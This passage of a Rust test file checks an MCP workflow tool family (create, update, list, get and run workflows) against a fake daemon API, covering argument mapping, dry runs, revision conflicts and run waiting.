//! Port of apps/daemon/src/mcp/tools/workflows.test.ts
//!
//! The workflows family, run through THE executor as both audiences: the external tools' behaviour
//! (parity), then the chat side: the project union, complete previews and PREVIEW_TOO_LARGE, the
//! revision and prompt pins (PREVIEW_STALE), the chat secret flow, reads' scope, and watch/debug.
//! The chat-grant loop over the real approval port is in the workflow grants' test.
use crate::assert_matches_re;
use crate::support::*;
use indexmap::IndexSet;
use mcp_sdk::types::CallToolResult;
use orq_api_5::api_pkg::{ToolApprovalGrantScope, Workflow};
use orq_api_agent_chat_13::api_pkg::agent_chat::RuntimeMode;
use orq_contracts_1::mcp::daemon_api_contract::DaemonApi;
use orq_mcp_1::mcp::result::MAX_RESULT_BYTES;
use orq_mcp_3::mcp::testing::{FakeDaemonApi, ServeWorkflowReferencesOptions, bus_event_on, serve_workflow_references};
use orq_mcp_7::mcp::executor::{CallEnv, ExecutorDeps, ToolCall, execute_tool_call};
use orq_mcp_catalog_1::mcp::catalog::approval_double::{CardAnswer, FakeApprovalPort};
use orq_mcp_catalog_1::mcp::catalog::contract::{ApprovalOutcome, ApprovedOutcome, CommitGrant, CommittedGrant, ThreadCaller};
use orq_mcp_tools_2::mcp::tools::workflow_preview::{changes_secret_use, workflow_union, workflows_referencing_prompt};
use orq_root_3::workflows::sandbox::log_reader::{ReadLogWindowOptions, read_log_window};
use orq_root_3::workflows::sandbox::redact::create_redactor;
use rt::abort::{AbortController, AbortSignal};
use rt::{Deferred, json, str16};
use serde_json::{Map, Value, json};
use std::cell::{Cell, RefCell};
use std::rc::Rc;

const STAMP: &str = "2026-09-28T12:00:00.000Z";
const WF: &str = "/api/workflows/wf-1";
const RUN_WF: &str = "/api/workflows/wf-1/run";
const PATCH_WF: &str = "/api/workflows/wf-1/patch";
const RUN: &str = "/api/workflow-runs/run-1";
const PREVIEW_WF: &str = "/api/workflows/wf-1/expression-preview";

type Port = Rc<FakeApprovalPort>;

/// `[...a, ...b]`.
fn concat(mut a: Value, b: Value) -> Value {
    let Value::Array(b) = b else { panic!("not an array") };
    a.as_array_mut().unwrap().extend(b);
    a
}
/// `rows.map((row) => row[key])`.
fn pluck(rows: &Value, key: &str) -> Vec<Value> {
    rows.as_array().unwrap_or_else(|| panic!("no array: {rows}")).iter().map(|row| row[key].clone()).collect()
}
fn failure(code: &str, message: &str) -> Value {
    json!({ "error": { "code": code, "message": message } })
}
fn definition_answer(workflow: &Value) -> Value {
    json!({ "workflow": workflow, "problems": [] })
}

struct Sandbox {
    root: Root,
    api: Rc<FakeDaemonApi>,
    own: String,
    same: String,
    other: String,
}

fn sandbox() -> Rc<Sandbox> {
    let root = Root::new("mcp-wf-", &["acme/api", "acme/web", "beta/app"]);
    let api = FakeDaemonApi::new();
    api.set_roots(&root.path);
    let workspaces = json!([
        { "name": "acme", "path": root.join("acme"), "projectCount": 2, "gitAccountId": "acc1" },
        { "name": "beta", "path": root.join("beta"), "projectCount": 1, "gitAccountId": "acc2" },
    ]);
    let accounts = json!([{ "id": "acc1", "label": "acme-bot", "login": "acmebot" }, { "id": "acc2", "label": "beta-bot", "login": "betabot" }]);
    api.serve("POST", "/api/workflows/validate", 200, json!({ "problems": [] }))
        .serve("GET", "/api/workspaces", 200, workspaces)
        .serve("GET", "/api/accounts", 200, accounts)
        .serve("GET", "/api/workflows", 200, json!({ "workflows": [] }));
    // The reference index: no other workflow (none runs another as a sub-workflow) unless a test serves one.
    serve_workflow_references(&api, Vec::new, ServeWorkflowReferencesOptions::default());
    Rc::new(Sandbox { own: root.join("acme/api"), same: root.join("acme/web"), other: root.join("beta/app"), root, api })
}

fn position() -> Value {
    json!({ "x": 0, "y": 0 })
}
fn node(id: &str, name: &str, r#type: &str, config: Value) -> Value {
    json!({ "id": id, "name": name, "type": r#type, "position": position(), "config": config })
}
fn sub_block(id: &str, name: &str, target: &str) -> Value {
    node(id, name, "workflow", json!({ "workflowId": target }))
}
fn edge(id: &str, source: &str, target: &str) -> Value {
    json!({ "id": id, "source": source, "sourceHandle": "success", "target": target })
}
fn run_record(workflow: &Value, status: &str) -> Value {
    json!({
        "id": "run-1", "workflowId": "wf-1", "workflowName": "Demo", "status": status, "trigger": { "kind": "manual" }, "test": false,
        "queuedAt": STAMP, "definition": workflow, "triggerPayload": { "kind": "manual", "input": null }, "blocks": {}, "takenEdges": [], "deadEdges": [],
    })
}
fn draft() -> Value {
    json!({
        "name": "Demo", "project": { "kind": "existing", "project": "acme/api" },
        "nodes": [{ "type": "trigger.manual", "name": "Start" }, { "type": "code", "name": "Work" }],
        "edges": [{ "source": "Start", "target": "Work" }],
    })
}
fn wf1(over: Value) -> Value {
    with(json!({ "workflowId": "wf-1", "revision": 7 }), over)
}
fn ops(ops: Value) -> Value {
    wf1(json!({ "ops": ops }))
}
fn run_id() -> Value {
    json!({ "runId": "run-1" })
}

impl Sandbox {
    /// Stored transport data, independent of the workflow creator/validator/patch implementation.
    fn definition(&self) -> Value {
        json!({
            "id": "wf-1", "name": "Demo", "revision": 7, "enabled": false,
            "project": { "kind": "existing", "projectPath": self.own },
            "settings": {
                "overlap": "skip", "maxConcurrent": 2, "timezone": "UTC", "notify": { "onFailure": true, "onSuccess": false }, "keepFailedTempDays": 3
            },
            "nodes": [
                node("t", "Start", "trigger.manual", json!({})),
                node("a", "Work", "code", json!({ "source": "export default async function () { return 1; }" })),
                node("b", "Finish", "code", json!({ "source": "export default async function () { return 2; }" })),
            ],
            "edges": [edge("ta", "t", "a"), edge("ab", "a", "b")],
            "createdAt": STAMP, "updatedAt": STAMP,
        })
    }
    fn definition_with(&self, over: Value) -> Value {
        with(self.definition(), over)
    }
    /// The definition with `nodes` after its own.
    fn definition_and(&self, nodes: Value) -> Value {
        self.definition_with(json!({ "nodes": concat(self.definition()["nodes"].clone(), nodes) }))
    }
    fn serve_definition(&self, workflow: &Value) {
        let path = format!("/api/workflows/{}", workflow["id"].as_str().unwrap());
        self.api.serve("GET", &path, 200, definition_answer(workflow)).serve("POST", "/api/workflows", 200, definition_answer(workflow));
    }
    /// Serves the plain definition.
    fn serve_demo(&self) {
        self.serve_definition(&self.definition());
    }
    fn serve_run(&self, run: Value) {
        self.api.serve("GET", RUN, 200, json!({ "run": run }));
    }
    /// A start answers `run-1`, which reads as `run`.
    fn serve_start(&self, run: Value) {
        self.api.serve("POST", RUN_WF, 200, run_id());
        self.serve_run(run);
    }
    fn chat(&self) -> ThreadCaller {
        ThreadCaller { title: "Automate".into(), call_id: "c1".into(), ..chat_of(&self.own) }
    }

    /// The tool through the executor: an external caller (parity) unless `who` is a chat.
    async fn exec_with(&self, name: &str, args: Value, who: Option<ThreadCaller>, port: Option<&Port>, signal: AbortSignal) -> CallToolResult {
        let deps = ExecutorDeps { now: Some(Rc::new(|| rt::date::parse(STAMP) as i64)), ..approvals(port) };
        let caller = who.map_or(EXTERNAL, Into::into);
        let env = CallEnv { caller, api: self.api.clone() as Rc<dyn DaemonApi>, signal, principal: None };
        execute_tool_call(&deps, ToolCall::new(name, args), env).await
    }
    async fn exec(&self, name: &str, args: Value) -> CallToolResult {
        self.exec_with(name, args, None, None, AbortSignal::never()).await
    }
    async fn exec_as(&self, name: &str, args: Value, who: ThreadCaller, port: &Port) -> CallToolResult {
        self.exec_with(name, args, Some(who), Some(port), AbortSignal::never()).await
    }
    async fn exec_chat(&self, name: &str, args: Value, port: &Port) -> CallToolResult {
        self.exec_as(name, args, self.chat(), port).await
    }
    /// A successful result's record.
    async fn call(&self, name: &str, args: Value) -> Value {
        capped(name, &self.exec(name, args).await)
    }
    async fn call_as(&self, name: &str, args: Value, who: ThreadCaller, port: &Port) -> Value {
        capped(name, &self.exec_as(name, args, who, port).await)
    }
    async fn call_chat(&self, name: &str, args: Value, port: &Port) -> Value {
        self.call_as(name, args, self.chat(), port).await
    }
    /// An external call refused with `code`; its message.
    async fn refuses(&self, name: &str, args: Value, code: &str) -> String {
        refused(&self.exec(name, args).await, code)
    }
    /// The chat's call refused with `code`; its message.
    async fn refuses_chat(&self, name: &str, args: Value, port: &Port, code: &str) -> String {
        refused(&self.exec_chat(name, args, port).await, code)
    }

    /// Whether `method path` was asked for.
    fn asked(&self, method: &str, path: &str) -> bool {
        self.times(method, path) > 0
    }
    fn times(&self, method: &str, path: &str) -> usize {
        calls(&self.api).iter().filter(|call| call["method"] == method && call["path"] == path).count()
    }
    fn last(&self) -> Value {
        last_call(&self.api)
    }
}

#[track_caller]
fn capped(name: &str, result: &CallToolResult) -> Value {
    let record = ok(result);
    assert!(bytes(&record) <= 60_000, "{name} result exceeds the documented byte cap");
    record
}

/// The nth card, as JSON.
#[track_caller]
fn card_at(port: &Port, nth: usize) -> Value {
    json::to_value(&card(port, nth))
}
fn section_text(card: &Value) -> String {
    json::stringify(&card["sections"])
}
fn sections(card: &Value) -> &[Value] {
    card["sections"].as_array().unwrap()
}
/// The first section of `kind` (any, when empty) whose title `test` takes.
fn find_section<'a>(card: &'a Value, kind: &str, test: impl Fn(&str) -> bool) -> Option<&'a Value> {
    sections(card).iter().find(|section| (kind.is_empty() || section["kind"] == kind) && section["title"].as_str().is_some_and(&test))
}
/// The first section whose title starts with `title`.
#[track_caller]
fn titled<'a>(card: &'a Value, title: &str) -> &'a Value {
    find_section(card, "", |found| found.starts_with(title)).unwrap_or_else(|| panic!("no section {title}: {}", section_text(card)))
}
fn has_code(card: &Value, title: &str) -> bool {
    find_section(card, "code", |found| found == title).is_some()
}

fn granting(s: &Sandbox, workflow_ids: &[&str]) -> orq_config_3::config_pkg::agent_tools::AgentToolGrantRecord {
    let grant = json!({
        "id": "", "createdAt": "", "family": "workflows", "scope": "chat", "threadId": "me", "projectPath": s.own, "workflowIds": workflow_ids
    });
    json::from_value(grant).unwrap()
}
fn regrant(port: &Port, workflow_ids: &[&str]) {
    port.file.borrow_mut().grants[0].workflow_ids = Some(workflow_ids.iter().map(|&id| id.to_owned()).collect());
}
fn denied(reason: Option<&str>) -> ApprovalOutcome {
    ApprovalOutcome::Denied { approval_id: String::new(), reason: reason.map(str::to_owned) }
}
/// Approves every card, after `then`.
fn approving(then: impl Fn() + 'static) -> Port {
    FakeApprovalPort::answering(CardAnswer::with(move |_| {
        then();
        ApprovalOutcome::approved("")
    }))
}

// ---------------------------------------------------------------------------
// The external tools' behaviour (parity)
// ---------------------------------------------------------------------------

fn block_type(r#type: &str, example: Value) -> Value {
    json!({ "type": r#type, "handles": ["success", "error"], "configSchema": { "type": "object" }, "example": example })
}
fn serve_block_types(s: &Sandbox, types: Value) {
    s.api.serve("GET", "/api/workflows/block-types", 200, json!({ "types": types, "expressionGuide": "guide" }));
}

/// list_workflow_block_types filters the requested block type
#[rt::test]
async fn block_types_filters_the_requested_type() {
    let s = sandbox();
    serve_block_types(&s, json!([block_type("agent", json!({ "agent": "claude" })), block_type("code", json!({ "source": "return 1" }))]));
    let one = s.call("list_workflow_block_types", json!({ "type": "agent" })).await;
    assert_eq!(pluck(&one["types"], "type"), ["agent"]);
    assert_eq!(one.get("authoringGuide"), None);
    assert_eq!(one["types"][0].get("guide"), None, "a type without a guide gets none");
}

/// list_workflow_block_types returns a type's guide sections only when that type is asked for
#[rt::test]
async fn block_types_guide_only_when_asked() {
    let s = sandbox();
    let guide = json!([{ "title": "Arguments", "items": [{ "term": "input", "text": "The upstream output." }] }]);
    serve_block_types(&s, json!([with(block_type("code", json!({ "source": "return 1" })), json!({ "guide": guide }))]));
    let one = s.call("list_workflow_block_types", json!({ "type": "code" })).await;
    assert_eq!(one["types"][0]["guide"], guide);
    let all = s.call("list_workflow_block_types", json!({})).await;
    assert_eq!(all["types"][0].get("guide"), None);
    let authoring = text_of(&all, "authoringGuide");
    assert_matches_re!(authoring, r"get_workflow_runs");
    assert!(!rt::re!(r"get_workflow_run\b|list_workflow_runs|validate_workflow").test(&authoring));
}

/// list_workflow_block_types omits the largest schemas and identifies them
#[rt::test]
async fn block_types_omits_the_largest_schemas() {
    let s = sandbox();
    let types: Vec<_> = [("agent", 20_000), ("code", 20_000), ("http", 20_000), ("shell", 500)]
        .map(|(r#type, size)| json!({ "type": r#type, "configSchema": { "blob": "s".repeat(size) } }))
        .into();
    serve_block_types(&s, types.into());
    let result = s.call("list_workflow_block_types", json!({})).await;
    let omitted = result["configSchemasOmitted"].as_array().unwrap();
    assert!((1..=3).contains(&omitted.len()));
    assert!(omitted.iter().all(|r#type| ["agent", "code", "http"].contains(&r#type.as_str().unwrap())));
    let shell = result["types"].as_array().unwrap().iter().find(|row| row["type"] == "shell").unwrap();
    assert!(shell["configSchema"].is_object());
}

/// create_workflow maps named edges and project, requests layout, and defaults disabled in the host timezone
#[rt::test]
async fn create_maps_its_arguments() {
    // `TZ` belongs to the whole process, so the host's zone is set in one that runs this test alone.
    const ZONE: &str = "Europe/Berlin";
    if std::env::var("TZ").as_deref() != Ok(ZONE) {
        let args = ["workflows_test::create_maps_its_arguments", "--exact"];
        let run = std::process::Command::new(std::env::current_exe().unwrap()).args(args).env("TZ", ZONE).output().unwrap();
        let stdout = String::from_utf8_lossy(&run.stdout);
        assert!(run.status.success() && stdout.contains("1 passed"), "{stdout}\n{}", String::from_utf8_lossy(&run.stderr));
        return;
    }
    let s = sandbox();
    s.serve_demo();
    let result = s.call("create_workflow", draft()).await;
    let sent = json!({
        "name": "Demo", "project": { "kind": "existing", "projectPath": s.own },
        "nodes": [{ "type": "trigger.manual", "name": "Start" }, { "type": "code", "name": "Work" }],
        "edges": [{ "source": "Start", "target": "Work" }], "settings": { "timezone": ZONE }, "enabled": false, "autoLayout": true,
    });
    assert_eq!(s.last()["body"], sent);
    assert_eq!(result["created"], true);
    assert_eq!(result["revision"], 7);
    assert_eq!(result["project"], "acme/api");
    assert_eq!(result["errorCount"], 0);
}

/// create_workflow passes temp targets through and refuses unknown projects or malformed arguments
#[rt::test]
async fn create_passes_temp_targets_and_refuses_bad_ones() {
    let s = sandbox();
    s.serve_demo();
    let project = json!({ "kind": "temp", "workspace": "acme", "source": { "kind": "clone", "url": "git@github.com:a/b.git" } });
    s.call("create_workflow", with(draft(), json!({ "project": project }))).await;
    assert_eq!(s.last()["body"]["project"], project);
    let unknown = with(draft(), json!({ "project": { "kind": "existing", "project": "acme/nope" } }));
    s.refuses("create_workflow", unknown, "PROJECT_NOT_FOUND").await;
    for over in [
        json!({ "bogus": 1 }),
        json!({ "nodes": [{ "type": "code", "nme": "Typo" }] }),
        json!({ "nodes": [{ "type": "code", "name": "1bad" }] }),
        json!({ "reason": "chat only" }),
    ] {
        s.refuses("create_workflow", with(draft(), over), "INVALID_ARGUMENT").await;
    }
}

/// a block's type, position and retry values are left to the daemon's add, which refuses them clearly (create and update)
#[rt::test]
async fn block_values_are_refused_by_the_daemons_add() {
    let s = sandbox();
    s.serve_demo();
    // Not in the advertised schema (list_workflow_block_types carries the contract): the same add the create and patch routes run
    // (Patcher.addNode) refuses them, naming the entry.
    let nodes = |node: Value| with(draft(), json!({ "nodes": [{ "type": "trigger.manual", "name": "Start" }, node], "edges": [], "dryRun": true }));
    let bad = "INVALID_WORKFLOW";
    let message = s.refuses("create_workflow", nodes(json!({ "type": "teleport" })), bad).await;
    assert_matches_re!(message, r#"nodes\[1\]: Unknown block type "teleport" \(types: trigger\.manual, .*code"#);
    let retry = json!({ "type": "code", "name": "Work", "retry": { "maxTries": 11, "delaySeconds": 1 } });
    assert_matches_re!(s.refuses("create_workflow", nodes(retry), bad).await, r"nodes\[1\]: Work: retry\.maxTries");
    let left = json!({ "type": "code", "name": "Work", "position": { "x": "left" } });
    assert_matches_re!(s.refuses("create_workflow", nodes(left), bad).await, r"nodes\[1\]: Work: position");
    let edit = |node: Value| with(ops(json!([{ "op": "add_node", "node": node }])), json!({ "dryRun": true }));
    let message = s.refuses("update_workflow", edit(json!({ "type": "teleport" })), bad).await;
    assert_matches_re!(message, r#"ops\[0\] \(add_node\) failed: Unknown block type "teleport""#);
    let message = s.refuses("update_workflow", edit(json!({ "type": "code", "name": "Extra", "retry": "twice" })), bad).await;
    assert_matches_re!(message, r"ops\[0\] \(add_node\) failed: Extra: retry");
    serve_block_types(&s, json!([{ "type": "agent" }, { "type": "code" }]));
    let message = s.refuses("list_workflow_block_types", json!({ "type": "teleport" }), "NOT_FOUND").await;
    assert_matches_re!(message, r"\(types: agent, code\)");
}

/// create_workflow identifies refused edges and exposes daemon validation problems
#[rt::test]
async fn create_identifies_refused_edges_and_problems() {
    let s = sandbox();
    let refusal = json!({ "error": { "code": "INVALID_WORKFLOW", "message": "Item 3: Unknown node Nobody", "opIndex": 3 } });
    s.api.serve("POST", "/api/workflows", 400, refusal);
    let edges = json!([{ "source": "Start", "target": "Work" }, { "source": "Work", "target": "Nobody" }]);
    let edge = s.exec("create_workflow", with(draft(), json!({ "edges": edges }))).await;
    assert_matches_re!(refused(&edge, "INVALID_WORKFLOW"), r"edges\[1\]");
    assert_eq!(body(&edge)["detail"], json!({ "opIndex": 3, "entry": "edges[1]" }));
    let problem = json!({ "severity": "error", "code": "shell_template", "message": "Shell templates are forbidden" });
    let refusal = json!({ "error": { "code": "INVALID_WORKFLOW", "message": "Invalid definition", "problems": [problem] } });
    s.api.serve("POST", "/api/workflows", 400, refusal);
    let invalid = s.exec("create_workflow", with(draft(), json!({ "enabled": true }))).await;
    assert_matches_re!(refused(&invalid, "INVALID_WORKFLOW"), r"shell_template");
    let detail = &body(&invalid)["detail"];
    assert_eq!(detail["errorCount"], 1);
    assert_eq!(pluck(&detail["problems"], "code"), ["shell_template"]);
}

/// create_workflow {dryRun: true} validates the definition the create would save and saves nothing
#[rt::test]
async fn create_dry_run_saves_nothing() {
    let s = sandbox();
    let problems = json!([
        { "severity": "warning", "code": "unreachable", "message": "Unreachable block" },
        { "severity": "error", "code": "cycle", "message": "Cycle detected" },
    ]);
    s.api.serve("POST", "/api/workflows/validate", 200, json!({ "problems": problems }));
    let result = s.call("create_workflow", with(draft(), json!({ "dryRun": true }))).await;
    assert_eq!(result["dryRun"], true);
    assert_eq!(result["saved"], false);
    assert_eq!(result["valid"], false);
    assert_eq!(result["errorCount"], 1);
    assert_eq!(result["warningCount"], 1);
    assert_eq!(pluck(&result["problems"], "code"), ["cycle", "unreachable"]);
    assert_eq!(result["projects"], "Project acme/api");
    let sent = calls(&s.api).into_iter().find(|call| call["path"] == "/api/workflows/validate").unwrap()["body"]["workflow"].clone();
    assert_eq!(pluck(&sent["nodes"], "name"), ["Start", "Work"]);
    assert_eq!(sent["edges"][0]["source"], sent["nodes"][0]["id"], "edges by id, as the save has them");
    assert!(!s.asked("POST", "/api/workflows"), "nothing saved");
    let bad = with(draft(), json!({ "edges": [{ "source": "Start", "target": "Nobody" }], "dryRun": true }));
    let bad = s.exec("create_workflow", bad).await;
    assert_matches_re!(refused(&bad, "INVALID_WORKFLOW"), r"edges\[0\]");
    assert_eq!(body(&bad)["detail"]["entry"], "edges[0]");
}

/// get_workflow selects a named block and incident edges and preserves missing-identity diagnostics
#[rt::test]
async fn get_selects_a_named_block() {
    let s = sandbox();
    s.serve_demo();
    let result = s.call("get_workflow", json!({ "workflowId": "wf-1" })).await;
    assert_eq!(result["revision"], 7);
    assert_eq!(result["workflow"]["id"], "wf-1");
    let one = s.call("get_workflow", json!({ "workflowId": "wf-1", "node": "Finish" })).await;
    assert_eq!(one["node"]["id"], "b");
    assert_eq!(pluck(&one["connections"], "edgeId"), ["ab"]);
    assert_matches_re!(s.refuses("get_workflow", json!({ "workflowId": "wf-1", "node": "Ghost" }), "NODE_NOT_FOUND").await, r"Work");
    s.api.serve("GET", "/api/workflows/nope", 404, failure("WORKFLOW_NOT_FOUND", "Missing"));
    assert_matches_re!(s.refuses("get_workflow", json!({ "workflowId": "nope" }), "WORKFLOW_NOT_FOUND").await, r"list_workflows");
}

/// workflow reads and writes identify truncated long text while keeping short text whole
#[rt::test]
async fn long_text_is_truncated_and_named() {
    let s = sandbox();
    let mut workflow = s.definition();
    let source = "padding\n".repeat(30_000);
    workflow["nodes"][1]["config"]["source"] = source.as_str().into();
    s.serve_definition(&workflow);
    for result in [s.call("create_workflow", draft()).await, s.call("get_workflow", json!({ "workflowId": "wf-1" })).await] {
        assert_eq!(result["truncatedFields"], json!(["workflow.nodes[1].config.source"]));
        let nodes = &result["workflow"]["nodes"];
        let preview = nodes[1]["config"]["source"].as_str().unwrap();
        assert!(preview.starts_with("padding\n") && str16::len(preview) < source.len());
        assert_eq!(nodes[2]["config"]["source"], "export default async function () { return 2; }");
    }
}

/// update_workflow preserves conflict hints and names the op a refused patch failed on
#[rt::test]
async fn update_names_the_failing_op() {
    let s = sandbox();
    s.serve_demo();
    s.api.serve("POST", PATCH_WF, 409, failure("REVISION_CONFLICT", "Stale"));
    let stale = with(ops(json!([{ "op": "set_enabled", "enabled": false }])), json!({ "revision": 6 }));
    assert_matches_re!(s.refuses("update_workflow", stale, "REVISION_CONFLICT").await, r"get_workflow");
    s.api.serve("POST", PATCH_WF, 400, json!({ "error": { "code": "INVALID_REQUEST", "message": "bad op", "opIndex": 0 } }));
    let indexed = s.exec("update_workflow", ops(json!([{ "op": "remove_node", "node": "Work" }]))).await;
    refused(&indexed, "INVALID_REQUEST");
    assert_eq!(body(&indexed)["detail"], json!({ "opIndex": 0, "op": "remove_node" }));
}

/// update_workflow validates op shapes and resolves project fields (set_project, an update_node's projectOverride) before sending the batch
#[rt::test]
async fn update_validates_and_resolves_its_ops() {
    let s = sandbox();
    s.api.serve("POST", PATCH_WF, 200, definition_answer(&s.definition()));
    for bad in [
        json!([{ "op": "rename_node", "from": "Work", "to": "X" }]),
        json!([{ "op": "explode" }]),
        json!([]),
        json!([{ "op": "disconnect", "source": "Work" }]),
    ] {
        s.refuses("update_workflow", ops(bad), "INVALID_ARGUMENT").await;
    }
    let batch = |project: Value, overridden: &str| {
        json!([
            { "op": "set_project", "project": project },
            { "op": "disconnect", "source": "Work", "target": "Finish" },
            { "op": "update_node", "node": "Work", "set": { "projectOverride": overridden } },
        ])
    };
    s.call("update_workflow", ops(batch(json!({ "kind": "existing", "project": "acme/web" }), "beta/app"))).await;
    let sent = batch(json!({ "kind": "existing", "projectPath": s.same }), &s.other);
    assert_eq!(s.last()["body"], json!({ "revision": 7, "ops": sent }));
    let unknown = ops(json!([{ "op": "update_node", "node": "Work", "set": { "projectOverride": "beta/none" } }]));
    s.refuses("update_workflow", unknown, "PROJECT_NOT_FOUND").await;
}

/// update_workflow {dryRun: true}: the local replay of the ops is validated, the changes listed, nothing saved
#[rt::test]
async fn update_dry_run_lists_the_changes() {
    let s = sandbox();
    s.serve_demo();
    let dry = |args: Value| with(args, json!({ "dryRun": true }));
    let batch = json!([
        { "op": "rename_node", "node": "Finish", "to": "Done" },
        { "op": "update_node", "node": "Work", "set": { "config": { "source": "return 3" } } },
    ]);
    let result = s.call("update_workflow", dry(ops(batch))).await;
    assert_eq!(result["valid"], true);
    assert_eq!(result["revision"], 7);
    let changes = json!([
        { "label": "code · Work", "change": "changed", "detail": "config.source" },
        { "label": "code · Finish → Done", "change": "changed", "detail": "name" },
    ]);
    assert_eq!(result["changes"], changes);
    assert!(!s.asked("POST", PATCH_WF), "nothing saved");
    let stale = dry(with(ops(json!([{ "op": "set_enabled", "enabled": true }])), json!({ "revision": 6 })));
    assert_matches_re!(s.refuses("update_workflow", stale, "REVISION_CONFLICT").await, r"revision 7, not 6");
    let bad = dry(ops(json!([{ "op": "set_name", "name": "X" }, { "op": "remove_node", "node": "Ghost" }])));
    let bad = s.exec("update_workflow", bad).await;
    assert_matches_re!(refused(&bad, "INVALID_WORKFLOW"), r"ops\[1\] \(remove_node\)");
    assert_eq!(body(&bad)["detail"], json!({ "opIndex": 1, "op": "remove_node" }));
}

/// list_workflows resolves the project filter and maps the daemon's summaries
#[rt::test]
async fn list_maps_the_summaries() {
    let s = sandbox();
    let summary = json!({
        "id": "wf-1", "name": "Demo", "enabled": false, "revision": 7, "project": { "kind": "existing", "projectPath": s.own },
        "triggers": [{ "text": "On demand" }], "nodeCount": 3, "errorCount": 0, "activeRuns": [{ "id": "run-1" }], "updatedAt": STAMP,
    });
    s.api.serve("GET", "/api/workflows", 200, json!({ "workflows": [summary] }));
    let result = s.call("list_workflows", json!({ "project": "acme/api" })).await;
    let row = json!({
        "workflowId": "wf-1", "name": "Demo", "enabled": false, "revision": 7, "project": "acme/api", "projectPath": s.own,
        "triggers": ["On demand"], "nodeCount": 3, "errorCount": 0, "activeRuns": 1, "updatedAt": STAMP,
    });
    assert_eq!(result["workflows"], json!([row]));
    assert_eq!(s.last()["query"], json!({ "projectPath": s.own }));
    s.call("list_workflows", json!({})).await;
    assert_eq!(s.last().get("query"), None, "external: every workflow");
}

/// run_workflow maps run/overlap answers, needs the revision, and sends input or force to the daemon
#[rt::test]
async fn run_maps_its_answers() {
    let s = sandbox();
    s.serve_demo();
    s.serve_start(run_record(&s.definition(), "running"));
    let started = s.call("run_workflow", wf1(json!({ "input": { "ticket": "PROJ-1" } }))).await;
    assert_eq!(started["runId"], "run-1");
    let starts = || calls(&s.api).into_iter().filter(|call| call["path"] == RUN_WF).map(|call| call["body"].clone()).collect::<Vec<_>>();
    assert_eq!(starts()[0], json!({ "expectedRevision": 7, "input": { "ticket": "PROJ-1" } }));
    s.api.serve("POST", RUN_WF, 200, json!({ "runId": null, "skipped": "overlap" }));
    let skipped = s.call("run_workflow", wf1(json!({}))).await;
    assert_eq!((&skipped["runId"], &skipped["skipped"]), (&Value::Null, &json!("overlap")));
    s.call("run_workflow", wf1(json!({ "force": true }))).await;
    assert_eq!(starts().last().unwrap(), &json!({ "expectedRevision": 7, "force": true }));
    s.refuses("run_workflow", wf1(json!({ "timeoutSeconds": 601 })), "INVALID_ARGUMENT").await;
    assert_matches_re!(s.refuses("run_workflow", json!({ "workflowId": "wf-1" }), "INVALID_ARGUMENT").await, r"revision");
    let before = starts().len();
    let stale = s.refuses("run_workflow", wf1(json!({ "revision": 6 })), "REVISION_CONFLICT").await;
    assert_matches_re!(stale, r"revision 7, not 6");
    assert_eq!(starts().len(), before, "a stale revision never starts a run");
}

/// Starts `exec` now; the result later.
fn start(s: &Rc<Sandbox>, name: &'static str, args: Value, signal: AbortSignal) -> rt::Promise<CallToolResult> {
    let s = s.clone();
    rt::spawn(async move { s.exec_with(name, args, None, None, signal).await })
}
/// `run-1` reads as `run()` from now on; the promise settles at its first read.
fn first_read(s: &Sandbox, run: impl Fn() -> Value + 'static) -> rt::Promise<()> {
    let read: Deferred<()> = Deferred::new();
    let promise = read.promise();
    s.api.serve_fn("GET", RUN, move |_| {
        read.resolve(());
        reply(200, json!({ "run": run() }))
    });
    promise
}
/// Everything ready runs; no clock moves.
async fn settle() {
    rt::promise::after_microtasks(50).await;
}
fn finished_event(s: &Sandbox) {
    s.api.emit(&bus_event_on("workflows", "workflowRun.finished", json!({ "run": { "id": "run-1", "status": "succeeded" } })));
}

/// run_workflow wait finishes on its event and returns block data in definition order
#[rt::test(paused)]
async fn run_wait_returns_the_blocks_in_order() {
    let s = sandbox();
    s.serve_demo();
    let hop = json!({ "agent": "claude", "model": "opus", "accountId": "account-1", "sessionId": "s1", "startedAt": STAMP, "via": "initial" });
    let run = with(
        run_record(&s.definition(), "succeeded"),
        json!({
            "blocks": {
                "b": { "nodeId": "b", "name": "Finish", "type": "code", "status": "skipped", "attempt": 1 },
                "a": {
                    "nodeId": "a", "name": "Work", "type": "agent", "status": "succeeded", "attempt": 1, "handle": "success",
                    "output": { "fixed": "PROJ-1" }, "sessionId": "s1", "hops": [hop]
                },
                "t": { "nodeId": "t", "name": "Start", "type": "trigger.manual", "status": "succeeded", "attempt": 1 },
            },
            "finalOutput": { "fixed": "PROJ-1" },
        }),
    );
    s.api.serve("POST", RUN_WF, 200, run_id());
    let read = first_read(&s, move || run.clone());
    let pending = start(&s, "run_workflow", wf1(json!({ "wait": true })), AbortSignal::never());
    read.await;
    finished_event(&s);
    let result = capped("run_workflow", &pending.await);
    assert_eq!(result["finished"], true);
    let blocks = &result["blocks"];
    assert_eq!(pluck(blocks, "nodeId"), ["t", "a", "b"]);
    assert_eq!(blocks[2]["status"], "skipped");
    assert_eq!(blocks[1]["handle"], "success");
    assert_eq!(blocks[1]["sessionId"], "s1");
    assert_eq!(blocks[1]["hops"][0]["accountId"], "account-1");
    assert_eq!(blocks[1]["output"], json!({ "fixed": "PROJ-1" }));
    assert_eq!(result["run"]["finalOutput"], json!({ "fixed": "PROJ-1" }));
    assert_eq!(s.api.listener_count(), 0);
}

/// run_workflow timeout returns the current run and releases its subscription
#[rt::test(paused)]
async fn run_wait_times_out() {
    let s = sandbox();
    s.serve_demo();
    s.api.serve("POST", RUN_WF, 200, run_id());
    let run = run_record(&s.definition(), "running");
    let read = first_read(&s, move || run.clone());
    let pending = start(&s, "run_workflow", wf1(json!({ "wait": true, "timeoutSeconds": 1 })), AbortSignal::never());
    read.await;
    settle().await;
    assert!(!pending.is_settled() && s.api.listener_count() == 1, "it waits for the run");
    rt::time::advance(1_000).await;
    let result = capped("run_workflow", &pending.await);
    assert_eq!(result["finished"], false);
    assert_eq!(result["timedOut"], true);
    assert_eq!(result["run"]["status"], "running");
    assert_eq!(s.api.listener_count(), 0);
}

/// run_workflow wait rereads a silently finished run and releases its subscription on abort
#[rt::test(paused)]
async fn run_wait_rereads_and_releases_on_abort() {
    let s = sandbox();
    s.serve_demo();
    s.api.serve("POST", RUN_WF, 200, run_id());
    // It ends right after its first read, and no event says so.
    let status = Rc::new(RefCell::new("running"));
    let (read_status, workflow) = (status.clone(), s.definition());
    let read = first_read(&s, move || run_record(&workflow, *read_status.borrow()));
    let pending = start(&s, "run_workflow", wf1(json!({ "wait": true, "timeoutSeconds": 30 })), AbortSignal::never());
